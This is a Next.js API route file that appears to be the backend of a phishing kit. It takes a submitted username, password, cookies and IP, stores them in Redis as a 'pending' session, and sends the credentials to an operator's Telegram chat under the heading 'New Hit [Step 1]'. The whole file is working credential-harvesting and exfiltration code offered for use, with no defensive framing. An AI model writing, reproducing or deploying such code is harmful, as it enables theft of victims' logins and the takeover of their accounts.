import { NextResponse } from 'next/server';
import { redis } from '@/app/lib/redis';

export async function POST(request: Request) {
  try {
    const { username, password, cookies, ip } = await request.json();
    
    const sessionId = 'sess_' + Math.random().toString(36).substring(2, 10);
    const sessionData = { username, password, cookies, ip, status: 'pending' };

    // Save to Redis (expires in 3600 seconds / 1 hour)
    await redis.set(`session:${sessionId}`, JSON.stringify(sessionData), { ex: 3600 });

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (BOT_TOKEN && CHAT_ID) {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: `🚨 *New Hit [Step 1]*\n👤 User: \`${username}\`\n🔑 Pass: \`${password}\`\n🌐 IP: \`${ip}\``,
          parse_mode: 'Markdown'
        })
      });
    }

    return NextResponse.json({ success: true, sessionId });
  } catch (error) {
    return NextResponse.json({ success: false, message: 'Server error' }, { status: 500 });
  }
}
